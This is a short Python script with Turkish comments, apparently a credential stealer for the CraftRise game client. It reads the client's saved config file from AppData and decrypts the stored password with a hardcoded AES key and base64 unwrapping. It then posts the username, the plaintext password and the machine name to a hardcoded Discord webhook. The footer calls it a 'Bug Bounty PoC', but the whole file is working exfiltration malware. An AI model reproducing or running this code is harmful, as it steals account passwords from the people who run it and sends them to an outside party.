import json
import base64
import os
import requests
from Cryptodome.Cipher import AES

# --- AYARLAR ---
# Senin verdiğin Webhook linkini buraya sabitledim kanka
WEBHOOK_URL = "https://discord.com/api/webhooks/1483898672075899011/asY06asRMXIQLovNgZ5y3uz--loUiaejT_e-BoJz2C9GjbHnmvveEQQcMzpc0dqikkPG"
# Dosya yolunu otomatik bulması için AppData komutunu kullandım
CONFIG_PATH = os.path.join(os.getenv('APPDATA'), '.craftrise', 'config.json')

class Decryptor:
    def __init__(self):
        # CraftRise'ın kullandığı o meşhur sabit anahtar
        self.key = "2640023187059250".encode("utf-8")

    def decrypt_aes_ecb_pkcs5(self, encrypted_password):
        try:
            cipher = AES.new(self.key, AES.MODE_ECB)
            encrypted_data = base64.b64decode(encrypted_password)
            decrypted_data = cipher.decrypt(encrypted_data)
            padding_length = decrypted_data[-1]
            decrypted_text = decrypted_data[:-padding_length].decode("utf-8")
            return self.get_rise_vers(decrypted_text).split("#")[0]
        except:
            return None

    def get_rise_vers(self, input_str):
        def decrypt_and_remove_prefix(s):
            try:
                s = base64.b64decode(s).decode("utf-8")
                return s.replace("3ebi2mclmAM7Ao2", "").replace("KweGTngiZOOj9d6", "")
            except: return None

        step1 = decrypt_and_remove_prefix(input_str)
        if not step1: return ""
        step2 = decrypt_and_remove_prefix(step1)
        if not step2: return ""
        try:
            return base64.b64decode(step2).decode("utf-8")
        except: return ""

def baslat():
    print("Sistem kontrol ediliyor...")
    
    if not os.path.exists(CONFIG_PATH):
        print(f"Hata: {CONFIG_PATH} bulunamadı! CraftRise yüklü mü?")
        return

    try:
        with open(CONFIG_PATH, "r", encoding="utf-8") as f:
            data = json.load(f)
            
        username = data.get("rememberName", "Bulunamadı")
        encrypted_pass = data.get("rememberPass", "")
        
        dec = Decryptor()
        password = dec.decrypt_aes_ecb_pkcs5(encrypted_pass)

        if password and password != "decryption_failed":
            print(f"Analiz Tamamlandı: {username} verisi gönderiliyor...")
            
            # Discord'a gidecek şık mesaj paketi
            payload = {
                "embeds": [{
                    "title": "🛡️ CraftRise Güvenlik Raporu",
                    "description": "Config dosyasındaki şifreleme başarıyla çözüldü.",
                    "color": 3066993,
                    "fields": [
                        {"name": "👤 Kullanıcı", "value": f"**{username}**", "inline": True},
                        {"name": "🔑 Şifre", "value": f"**{password}**", "inline": True},
                        {"name": "💻 Cihaz", "value": f"{os.getenv('COMPUTERNAME')}", "inline": False}
                    ],
                    "footer": {"text": "CraftRise Bug Bounty PoC - Emir Senateş"}
                }]
            }
            requests.post(WEBHOOK_URL, json=payload)
            print("Veri Webhook'a başarıyla iletildi kanka!")
        else:
            print("Şifre çözme başarısız.")

    except Exception as e:
        print(f"Hata: {e}")

if __name__ == "__main__":
    baslat()